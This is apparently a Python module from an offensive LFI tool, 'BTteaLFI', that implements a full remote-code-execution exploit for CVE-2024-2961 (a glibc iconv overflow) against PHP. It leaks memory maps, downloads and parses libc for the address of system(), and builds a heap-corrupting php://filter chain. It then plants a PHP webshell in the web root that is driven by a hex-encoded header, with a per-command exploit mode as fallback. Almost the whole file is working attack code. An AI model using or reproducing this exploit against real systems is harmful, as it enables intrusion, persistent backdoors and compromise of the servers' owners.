# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
import struct
import string
import random
import time
import base64
import zlib
from lib.os_shell.base import BaseRceHandler
from lib.logger import random_string


# ======================================================================
# CVE-2024-2961 helpers — ELF parser & payload construction
# ======================================================================

def _p64(n):
    return struct.pack('<Q', n & 0xFFFFFFFFFFFFFFFF)


def _u64(data):
    return struct.unpack('<Q', data[:8])[0]


def _zlib_raw_compress(data):
    return zlib.compress(data, 9)[2:-4]


def _b64_encode(data):
    return base64.b64encode(data)


def _qpe(data):
    return ''.join(f'={x:02X}' for x in data).encode()


def _chunked_chunk(data, size=None):
    if size is None:
        size = len(data) + 8
    keep = len(data) + len(b'\n\n')
    hex_len = f'{len(data):x}'.rjust(size - keep, '0')
    return hex_len.encode() + b'\n' + data + b'\n'


def _compressed_bucket(data):
    return _chunked_chunk(data, 0x8000)


def _ptr_bucket(*ptrs, size=None):
    if size is not None:
        assert len(ptrs) * 8 == size
    bucket = b''.join(_p64(p) for p in ptrs)
    bucket = _qpe(bucket)
    bucket = _chunked_chunk(bucket)
    bucket = _chunked_chunk(bucket)
    bucket = _chunked_chunk(bucket)
    return _compressed_bucket(bucket)


def _random_shell_name():
    chars = string.ascii_letters
    return ''.join(random.choice(chars) for _ in range(6))


def _parse_elf_symbols(data, wanted):
    """Find symbol virtual addresses in an ELF binary (no pwntools).

    Returns ``{name: offset, ...}`` for symbols found in *wanted*.
    """
    if data[:4] != b'\x7fELF':
        return {}
    is_64 = data[4] == 2
    if not is_64:
        return {}

    e_shoff = struct.unpack_from('<Q', data, 0x28)[0]
    e_shentsize = struct.unpack_from('<H', data, 0x3A)[0]
    e_shnum = struct.unpack_from('<H', data, 0x3C)[0]

    sections = []
    for i in range(e_shnum):
        off = e_shoff + i * e_shentsize
        sh_name = struct.unpack_from('<I', data, off)[0]
        sh_type = struct.unpack_from('<I', data, off + 4)[0]
        sh_addr = struct.unpack_from('<Q', data, off + 0x10)[0]
        sh_offset = struct.unpack_from('<Q', data, off + 0x18)[0]
        sh_size = struct.unpack_from('<Q', data, off + 0x20)[0]
        sh_link = struct.unpack_from('<I', data, off + 0x28)[0]
        sh_entsize = struct.unpack_from('<Q', data, off + 0x38)[0]
        sections.append({
            'name_idx': sh_name, 'type': sh_type,
            'addr': sh_addr, 'offset': sh_offset,
            'size': sh_size, 'link': sh_link,
            'entsize': sh_entsize,
        })

    result = {}
    # SHT_DYNSYM = 11
    for sec in sections:
        if sec['type'] != 11:
            continue
        strtab = sections[sec['link']]
        str_data = data[strtab['offset']:
                        strtab['offset'] + strtab['size']]
        ent_sz = sec['entsize'] or 24
        count = sec['size'] // ent_sz
        for j in range(count):
            eo = sec['offset'] + j * ent_sz
            st_name = struct.unpack_from('<I', data, eo)[0]
            st_value = struct.unpack_from('<Q', data, eo + 8)[0]
            if st_name >= len(str_data):
                continue
            end = str_data.index(b'\x00', st_name)
            sym_name = str_data[st_name:end].decode('ascii', 'ignore')
            if sym_name in wanted:
                result[sym_name] = st_value
            if len(result) == len(wanted):
                return result
        break

    return result


# ======================================================================
# CVE-2024-2961 handler — glibc iconv buffer overflow
# ======================================================================

class Cve2024_2961Handler(BaseRceHandler):
    """RCE via CVE-2024-2961 (glibc iconv ``ISO-2022-CN-EXT`` overflow).

    When php://filter is read-only (not executable), this technique
    exploits a heap buffer overflow in glibc's iconv to corrupt
    ``zend_mm_heap`` and hijack PHP's allocator hooks to call
    ``system()``.

    Flow:
      1. Detect — confirm ``ISO-2022-CN-EXT`` charset is available.
      2. Leak  — read ``/proc/self/maps`` to find heap & libc base.
      3. Resolve — download libc binary, find ``system`` / ``malloc``
         / ``realloc`` offsets.
      4. Exploit — build heap-spray filter chain that overwrites
         ``zend_mm_heap->custom_heap`` with libc hooks, then trigger
         ``system(<write-webshell-cmd>)``.
      5. Shell — subsequent commands go through the webshell.

    If ``/proc/self/maps`` is not readable, brute-forces heap
    addresses at 2 MiB alignment.  The exploit does NOT crash the
    PHP worker permanently — a failed attempt just kills one worker,
    which is respawned automatically.
    """

    HEAP_SIZE = 2 * 1024 * 1024
    BUG = '劄'.encode('utf-8')

    # zend_mm_heap structure offsets per PHP major version
    HEAP_LAYOUTS = [
        # PHP 8.0 – 8.3+
        {'free_slot': 0x20, 'use_custom_heap': 0x140,
         'custom_heap': 0x168, 'label': 'PHP 8.x'},
    ]

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._wrapper_target = self.finding.extra.get(
            'wrapper_target', self.config.php_wrap_target)
        self._shell_path = None
        self._shell_name = None
        self._shell_url = None
        self._web_root = None
        self._direct_pwn = False
        self._pwn_combos = []

    def setup(self):
        if not self._detect_charset():
            return False

        self.logger.info(
            'ISO-2022-CN-EXT charset available — '
            'target may be vulnerable to CVE-2024-2961', bold=True)

        return self._full_exploit()

    def execute(self, cmd):
        # Mode 1: webshell via HTTP
        if self._shell_url:
            hex_cmd = cmd.encode().hex()
            self.logger.payload(
                f'{self._shell_url} (header) X-C: {hex_cmd}')
            try:
                resp = self.client.send_request(
                    url_override=self._shell_url,
                    extra_headers={'X-C': hex_cmd},
                    method_override='GET')
            except Exception:
                resp = None
            if resp == 'Q':
                return 'Q'
            if resp is None:
                return None
            return self._extract_output(resp.body)

        # Mode 2: webshell via LFI include
        if self._shell_path:
            hex_cmd = cmd.encode().hex()
            resp = self._send_lfi(
                self._shell_path,
                extra_headers={'X-C': hex_cmd})
            if resp == 'Q':
                return 'Q'
            if resp is None:
                return None
            return self._extract_output(resp.body)

        # Mode 3: direct pwn — run command via fresh exploit each time
        if self._direct_pwn:
            return self._direct_exec(cmd)

        return None

    def _direct_exec(self, cmd):
        outfile = f'/tmp/.btlfi_{_random_shell_name()}'
        full_cmd = (f'sleep 2; {cmd} > {outfile} 2>&1; '
                    f'kill -9 $PPID')
        self.logger.payload(
            f'[CVE-2024-2961 direct exec] {cmd}')

        ok = self._run_pwn_command_raw(full_cmd)
        if not ok:
            self.logger.warning(
                'exploit failed — command may not have executed')
            return None

        time.sleep(1)
        data = self._read_remote_b64(outfile)
        self._run_pwn_command_raw(
            f'sleep 2; rm -f {outfile}; kill -9 $PPID')

        if data is None:
            self.logger.warning(
                'command executed but output could not be retrieved '
                '(blind mode)')
            return ''

        return data.decode('utf-8', 'replace')

    def _run_pwn_command(self, cmd):
        return self._run_pwn_command_raw(
            f'sleep 2; kill -9 $PPID; {cmd}')

    def _run_pwn_command_raw(self, full_cmd):
        for heap_addr, symbols in self._pwn_combos:
            for layout in self.HEAP_LAYOUTS:
                for pad in (20, 30, 40):
                    if len(full_cmd.encode()) + 1 > layout[
                            'use_custom_heap']:
                        continue
                    try:
                        path = self._build_exploit_path(
                            full_cmd, heap_addr, symbols, layout, pad)
                    except Exception:
                        continue
                    start = time.time()
                    try:
                        self._send_lfi(path, silent=True)
                    except Exception:
                        pass
                    elapsed = time.time() - start
                    if elapsed >= 1.0:
                        return True
        return False

    def cleanup(self):
        if self._shell_name and self._web_root:
            path = f'{self._web_root}/{self._shell_name}'
            self.execute(f'rm -f {path}')

    # -- detection -------------------------------------------------------

    def _detect_charset(self):
        payload = (
            f'php://filter/convert.iconv.UTF-8.ISO-2022-CN-EXT'
            f'/resource={self._wrapper_target}')

        resp = self._send_lfi(payload)
        if resp == 'Q' or resp is None:
            return False

        if resp.body and len(resp.body) > 0:
            body_lower = resp.body.lower()
            if 'unknown' in body_lower and 'charset' in body_lower:
                return False
            if 'iconv' in body_lower and 'error' in body_lower:
                return False
            return True

        return False

    # -- file read via LFI -----------------------------------------------

    def _read_remote_b64(self, path):
        """Read a remote file through LFI with base64 encoding."""
        payload = (
            f'php://filter/convert.base64-encode'
            f'/resource={path}')
        resp = self._send_lfi(payload)
        if resp == 'Q' or resp is None:
            return None
        body = resp.body or ''
        # Find the longest base64 chunk in the response
        candidates = re.findall(
            r'[A-Za-z0-9+/]{16,}={0,2}', body)
        if not candidates:
            return None
        b64_str = max(candidates, key=len)
        try:
            return base64.b64decode(b64_str)
        except Exception:
            return None

    # -- /proc/self/maps parsing -----------------------------------------

    def _get_regions(self):
        maps_data = self._read_remote_b64('/proc/self/maps')
        if maps_data is None:
            return None
        maps_text = maps_data.decode('utf-8', 'ignore')
        self.logger.debug(
            f'maps: {len(maps_data)} bytes, '
            f'{maps_text.count(chr(10))} lines')
        pattern = re.compile(
            r'^([0-9a-f]+)-([0-9a-f]+)\s+([-rwx]{3}[ps])\s+'
            r'[0-9a-f]+\s+\S+\s+\d+[ \t]*(.*?)$',
            re.MULTILINE)
        regions = []
        for m in pattern.finditer(maps_text):
            start = int(m.group(1), 16)
            stop = int(m.group(2), 16)
            perms = m.group(3)
            path = m.group(4).strip()
            regions.append((start, stop, perms, path))
        self.logger.debug(f'parsed {len(regions)} regions')
        return regions

    def _find_main_heap(self, regions):
        """Return candidate heap base addresses.

        PHP's Zend MM allocates 2 MiB-aligned segments inside larger
        anonymous mappings.  When the mapping is exactly 2 MiB and
        2 MiB-aligned, the heap header sits at ``stop - 2 MiB + 0x40``.
        When the mapping is larger (e.g. glibc ``[heap]``), scan for
        every possible 2 MiB-aligned segment inside it.
        """
        VALID_PATHS = ('', '[anon:zend_alloc]')
        candidates = []
        seen = set()

        for start, stop, perms, path in reversed(regions):
            size = stop - start
            if perms != 'rw-p' or size < self.HEAP_SIZE:
                continue
            if path not in VALID_PATHS:
                continue

            # Exact 2 MiB segment, aligned stop → header at start + 0x40
            if (stop & (self.HEAP_SIZE - 1)) == 0:
                addr = stop - self.HEAP_SIZE + 0x40
                if addr not in seen:
                    self.logger.debug(
                        f'zend heap candidate: {hex(addr)} '
                        f'(from {hex(start)}-{hex(stop)})')
                    candidates.append(addr)
                    seen.add(addr)

            # Larger anonymous region: scan for 2 MiB-aligned segments
            if size > self.HEAP_SIZE:
                seg_start = (start + self.HEAP_SIZE - 1) & ~(
                    self.HEAP_SIZE - 1)
                while seg_start + self.HEAP_SIZE <= stop:
                    addr = seg_start + 0x40
                    if addr not in seen:
                        self.logger.debug(
                            f'zend heap candidate: {hex(addr)} '
                            f'(inside {hex(start)}-{hex(stop)})')
                        candidates.append(addr)
                        seen.add(addr)
                    seg_start += self.HEAP_SIZE

        return candidates

    def _find_libc_region(self, regions):
        for start, stop, perms, path in regions:
            if ('libc-' in path or 'libc.so' in path) and 'r-' in perms:
                return start, path
        return None, None

    # -- libc download & symbol resolution --------------------------------

    def _resolve_symbols(self, regions):
        libc_base, libc_path = self._find_libc_region(regions)
        if libc_base is None:
            self.logger.warning('could not find libc in memory maps')
            return None

        # Cache: skip re-download if libc path is the same
        if (hasattr(self, '_libc_offsets')
                and self._libc_path_cache == libc_path):
            offsets = self._libc_offsets
            return {
                'system': libc_base + offsets['__libc_system'],
                'malloc': libc_base + offsets['__libc_malloc'],
                'realloc': libc_base + offsets['__libc_realloc'],
            }

        self.logger.info(
            f'libc found at {hex(libc_base)}: {libc_path}')
        self.logger.info('downloading libc (this may take a moment)...')

        libc_data = self._read_remote_b64(libc_path)
        if libc_data is None:
            self.logger.warning('failed to download libc')
            return None

        self.logger.info(
            f'libc downloaded ({len(libc_data)} bytes)')

        wanted = {'__libc_system', '__libc_malloc', '__libc_realloc'}
        syms = _parse_elf_symbols(libc_data, wanted)
        if len(syms) < 3:
            self.logger.warning(
                f'could not resolve all libc symbols '
                f'(found: {list(syms.keys())})')
            return None

        self._libc_offsets = syms
        self._libc_path_cache = libc_path

        return {
            'system': libc_base + syms['__libc_system'],
            'malloc': libc_base + syms['__libc_malloc'],
            'realloc': libc_base + syms['__libc_realloc'],
        }

    # -- exploit payload --------------------------------------------------

    def _build_exploit_path(self, command, heap_addr, symbols,
                            layout, pad=20):
        ADDR_HEAP = heap_addr
        ADDR_FREE_SLOT = ADDR_HEAP + layout['free_slot']
        ADDR_CUSTOM_HEAP = ADDR_HEAP + layout['custom_heap']
        USE_CUSTOM_HEAP_SIZE = layout['use_custom_heap']
        ADDR_FAKE_BIN = ADDR_FREE_SLOT - 0x10

        ADDR_EMALLOC = symbols['malloc']
        ADDR_EFREE = symbols['system']
        ADDR_EREALLOC = symbols['realloc']

        CS = 0x100

        # Pad chunks
        pad_size = CS - 0x18
        pad_data = b'\x00' * pad_size
        pad_data = _chunked_chunk(pad_data, len(pad_data) + 6)
        pad_data = _chunked_chunk(pad_data, len(pad_data) + 6)
        pad_data = _chunked_chunk(pad_data, len(pad_data) + 6)
        pad_chunk = _compressed_bucket(pad_data)

        # Step 1: allocate then free to reverse freelist order
        s1 = b'\x00'
        s1 = _chunked_chunk(s1)
        s1 = _chunked_chunk(s1)
        s1 = _chunked_chunk(s1, CS)
        step1 = _compressed_bucket(s1)

        # Step 2: write fake pointer; prefixed with "0\n" so the last
        #   dechunk strips it before the iconv conversion
        step2_size = 0x48
        s2 = b'\x00' * (step2_size + 8)
        s2 = _chunked_chunk(s2, CS)
        s2 = _chunked_chunk(s2)
        step2 = _compressed_bucket(s2)

        s2w = b'0\n'.ljust(step2_size, b'\x00') + _p64(ADDR_FAKE_BIN)
        s2w = _chunked_chunk(s2w, CS)
        s2w = _chunked_chunk(s2w)
        step2_write = _compressed_bucket(s2w)

        # Step 3: trigger overflow
        s3 = b'\x00' * CS
        s3 = _chunked_chunk(s3)
        s3 = _chunked_chunk(s3)
        s3 = _chunked_chunk(s3)
        step3 = _compressed_bucket(s3)

        s3o = b'\x00' * (CS - len(self.BUG)) + self.BUG
        s3o = _chunked_chunk(s3o)
        s3o = _chunked_chunk(s3o)
        s3o = _chunked_chunk(s3o)
        step3_overflow = _compressed_bucket(s3o)

        # Step 4: allocate at corrupted freelist → land on zend_mm_heap
        s4 = b'=00' + b'\x00' * (CS - 1)
        s4 = _chunked_chunk(s4)
        s4 = _chunked_chunk(s4)
        s4 = _chunked_chunk(s4)
        step4 = _compressed_bucket(s4)

        # Overwrite free_slot + custom_heap
        pwn_ptrs = [
            0x200000, 0,
            # free_slot[0..12]
            0, 0,
            ADDR_CUSTOM_HEAP,     # 0x18 → slot for 0x18-size alloc
            0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
            ADDR_HEAP,            # 0x140 → use_custom_heap = non-zero
            0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
        ]
        step4_pwn = _ptr_bucket(*pwn_ptrs, size=CS)

        # Custom heap hooks → libc functions
        step4_hooks = _ptr_bucket(
            ADDR_EMALLOC, ADDR_EFREE, ADDR_EREALLOC, size=0x18)

        # The command chunk — allocated at use_custom_heap offset
        cmd_bytes = command.encode() + b'\x00'
        assert len(cmd_bytes) <= USE_CUSTOM_HEAP_SIZE, \
            f'command too long ({len(cmd_bytes)}/{USE_CUSTOM_HEAP_SIZE})'
        cmd_bytes = cmd_bytes.ljust(USE_CUSTOM_HEAP_SIZE, b'\x00')

        cmd_chunk = _qpe(cmd_bytes)
        cmd_chunk = _chunked_chunk(cmd_chunk)
        cmd_chunk = _chunked_chunk(cmd_chunk)
        cmd_chunk = _chunked_chunk(cmd_chunk)
        step4_cmd = _compressed_bucket(cmd_chunk)

        # Assemble all pages
        pages = (
            step4 * 3
            + step4_pwn
            + step4_hooks
            + step4_cmd
            + step3_overflow
            + pad_chunk * pad
            + step1 * 3
            + step2_write
            + step2 * 2
        )

        resource = _zlib_raw_compress(_zlib_raw_compress(pages))
        resource = _b64_encode(resource).decode()
        # URL-encode base64 chars that collide with form encoding:
        #   + → %2B  (otherwise decoded as space)
        #   = → %3D  (otherwise treated as param separator)
        resource = resource.replace('+', '%2B').replace('=', '%3D')
        resource = f'data:text/plain;base64,{resource}'

        filters = '|'.join([
            'zlib.inflate', 'zlib.inflate',
            'dechunk', 'convert.iconv.L1.L1',
            'dechunk', 'convert.iconv.L1.L1',
            'dechunk', 'convert.iconv.L1.L1',
            'dechunk', 'convert.iconv.UTF-8.ISO-2022-CN-EXT',
            'convert.quoted-printable-decode',
            'convert.iconv.L1.L1',
        ])

        return f'php://filter/read={filters}/resource={resource}'

    # -- main exploit orchestration ---------------------------------------

    COMMON_WEB_ROOTS = [
        '/var/www/html',
        '/var/www/public',
        '/var/www',
        '/usr/share/nginx/html',
        '/srv/http',
        '/srv/www',
    ]

    def _full_exploit(self):
        # Phase 1: scan worker memory layouts
        all_combos = self._scan_workers()
        if not all_combos:
            return False
        self._pwn_combos = all_combos

        # Phase 2: try webshell in web root (fast persistent shell)
        if not self.config.direct_pwn:
            if self._try_webshell_mode(all_combos):
                return True

        # Phase 3: direct pwn mode (each command = new exploit)
        if self.config.direct_pwn:
            self.logger.info(
                '--direct-pwn: skipping webshell, using direct '
                'command mode', bold=True)
        else:
            self.logger.info(
                'webshell failed — switching to direct command mode',
                bold=True)
        self.logger.info(
            'each command runs a fresh exploit (~6s per command)')

        # Verify pwn works with a simple test
        test_file = f'/tmp/.btlfi_{_random_shell_name()}'
        test_marker = 'BTLFI_PWN_VERIFY_' + _random_shell_name()
        test_ok = self._run_pwn_command_raw(
            f'sleep 2; echo {test_marker} > {test_file}; '
            f'kill -9 $PPID')
        if test_ok:
            time.sleep(1)
            data = self._read_remote_b64(test_file)
            self._run_pwn_command_raw(
                f'sleep 2; rm -f {test_file}; kill -9 $PPID')
            if data and test_marker.encode() in data:
                self._direct_pwn = True
                self.logger.info(
                    'direct command execution established '
                    '(with output)', bold=True)
                return True
            else:
                self._direct_pwn = True
                self.logger.warning(
                    'Blind RCE achieved via CVE-2024-2961 '
                    'exploitation (commands will produce no output)')
                return True

        self.logger.warning(
            'CVE-2024-2961 exploitation failed after all attempts')
        return False

    def _scan_workers(self):
        all_combos = []
        seen_heaps = set()

        SCAN_ROUNDS = 20
        self.logger.info(
            f'scanning worker memory layouts '
            f'({SCAN_ROUNDS} probes)...')
        for _ in range(SCAN_ROUNDS):
            regions = self._get_regions()
            if regions is None:
                self.logger.warning('/proc/self/maps not readable')
                return []

            heaps = self._find_main_heap(regions)
            if not heaps:
                continue

            symbols = self._resolve_symbols(regions)
            if symbols is None:
                continue

            for h in heaps[:2]:
                key = (h, symbols['system'])
                if key not in seen_heaps:
                    seen_heaps.add(key)
                    all_combos.append((h, symbols))
                    self.logger.info(
                        f'found worker: heap={hex(h)}, '
                        f'system={hex(symbols["system"])}')

        if not all_combos:
            self.logger.warning(
                'could not find any exploitable worker layout')

        self.logger.info(
            f'collected {len(all_combos)} unique worker layout(s), '
            f'starting exploitation...')
        return all_combos

    def _try_webshell_mode(self, all_combos):
        candidates = self._web_root_candidates()
        if not candidates:
            self.logger.info(
                'no web root candidates to try')
            return False

        for func_name in self._get_available_exec_funcs():
            self._shell_name = _random_shell_name() + '.php'
            exec_code = self._php_exec_code(
                func_name,
                'hex2bin($_SERVER["HTTP_X_C"])')
            shell_code = (
                f'<?php echo"{self.prefix_marker}";'
                f'{exec_code};'
                f'echo"{self.suffix_marker}";die;?>'
            )

            for web_root in candidates:
                self.logger.info(
                    f'trying web root: {web_root} '
                    f'({func_name})')
                write_cmd = (
                    f"echo -n '{shell_code}' > "
                    f"{web_root}/{self._shell_name}"
                )

                EXPLOIT_ROUNDS = 10
                for rnd in range(EXPLOIT_ROUNDS):
                    for heap_addr, symbols in all_combos:
                        for layout in self.HEAP_LAYOUTS:
                            for pad in (20, 30, 40):
                                ok = self._attempt_exploit(
                                    heap_addr, symbols,
                                    layout, pad,
                                    write_cmd, web_root)
                                if ok:
                                    self._exec_func = func_name
                                    self._web_root = web_root
                                    return True

        self._shell_name = None
        return False

    def _web_root_candidates(self):
        candidates = []

        # 1. User-specified --web-root takes priority
        if self.config.web_root:
            candidates.append(self.config.web_root.rstrip('/'))
            return candidates

        # 2. Physical path detected from error messages
        phys = self.finding.extra.get('physical_path', '')
        if phys:
            if phys.endswith('.php') or '.' in phys.rsplit('/', 1)[-1]:
                phys = phys.rsplit('/', 1)[0]
            if phys and phys not in candidates:
                candidates.append(phys)

        # 3. Common web root paths
        for p in self.COMMON_WEB_ROOTS:
            if p not in candidates:
                candidates.append(p)

        return candidates

    def _attempt_exploit(self, heap_addr, symbols, layout, pad,
                         write_cmd, web_root):
        label = layout['label']
        self.logger.info(
            f'attempting exploit (heap={hex(heap_addr)}, '
            f'{label}, pad={pad})...')

        # Sleep first (timing oracle), then kill parent to stop
        # random system() calls, then run the actual command.
        full_cmd = f'sleep 2; kill -9 $PPID; {write_cmd}'

        if len(full_cmd.encode()) + 1 > layout['use_custom_heap']:
            self.logger.debug('command too long for this layout')
            return False

        try:
            path = self._build_exploit_path(
                full_cmd, heap_addr, symbols, layout, pad)
        except (AssertionError, Exception) as e:
            self.logger.debug(f'payload build failed: {e}')
            return False

        self.logger.payload(f'[CVE-2024-2961 exploit payload, '
                            f'{len(path)} chars]')

        start = time.time()
        try:
            resp = self._send_lfi(path, silent=True)
        except Exception:
            resp = None
        elapsed = time.time() - start

        if resp is None:
            self.logger.info(
                f'connection reset after {elapsed:.1f}s — '
                f'worker crashed (expected)')
        elif elapsed >= 1.0:
            self.logger.info(
                f'exploit returned after {elapsed:.1f}s — '
                f'checking webshell...')
        else:
            self.logger.debug(
                f'returned in {elapsed:.1f}s — '
                f'body length={len(resp.body) if resp and resp.body else 0}')
            # Don't give up on fast return — the kill might have
            # happened but PHP responded before the sleep completed.
            # Always try to verify the webshell.

        # Verify the webshell: access it directly via HTTP since the
        # LFI may be read-only (file_get_contents, not include).
        t = self.config.target.parsed_url
        base = f'{t.protocol}://{t.netloc}'
        shell_url = f'{base}/{self._shell_name}'
        test_marker = random_string()
        hex_test = f'echo {test_marker}'.encode().hex()

        try:
            resp2 = self.client.send_request(
                url_override=shell_url,
                extra_headers={'X-C': hex_test},
                method_override='GET')
        except Exception:
            resp2 = None

        if resp2 and resp2.body and test_marker in resp2.body:
            self.logger.info(
                f'webshell at {shell_url}', bold=True)
            self._shell_url = shell_url
            return True

        # Fallback: try via LFI include (in case include() is used)
        self._shell_path = (
            f'{web_root}/{self._shell_name}')
        resp3 = self._send_lfi(
            self._shell_path,
            extra_headers={'X-C': hex_test})
        if resp3 and resp3 != 'Q' and resp3.body:
            if test_marker in resp3.body:
                self.logger.info(
                    f'webshell at {self._shell_path}',
                    bold=True)
                self._shell_url = None
                return True

        self.logger.debug('webshell verification failed')
        self._shell_path = None
        self._shell_url = None
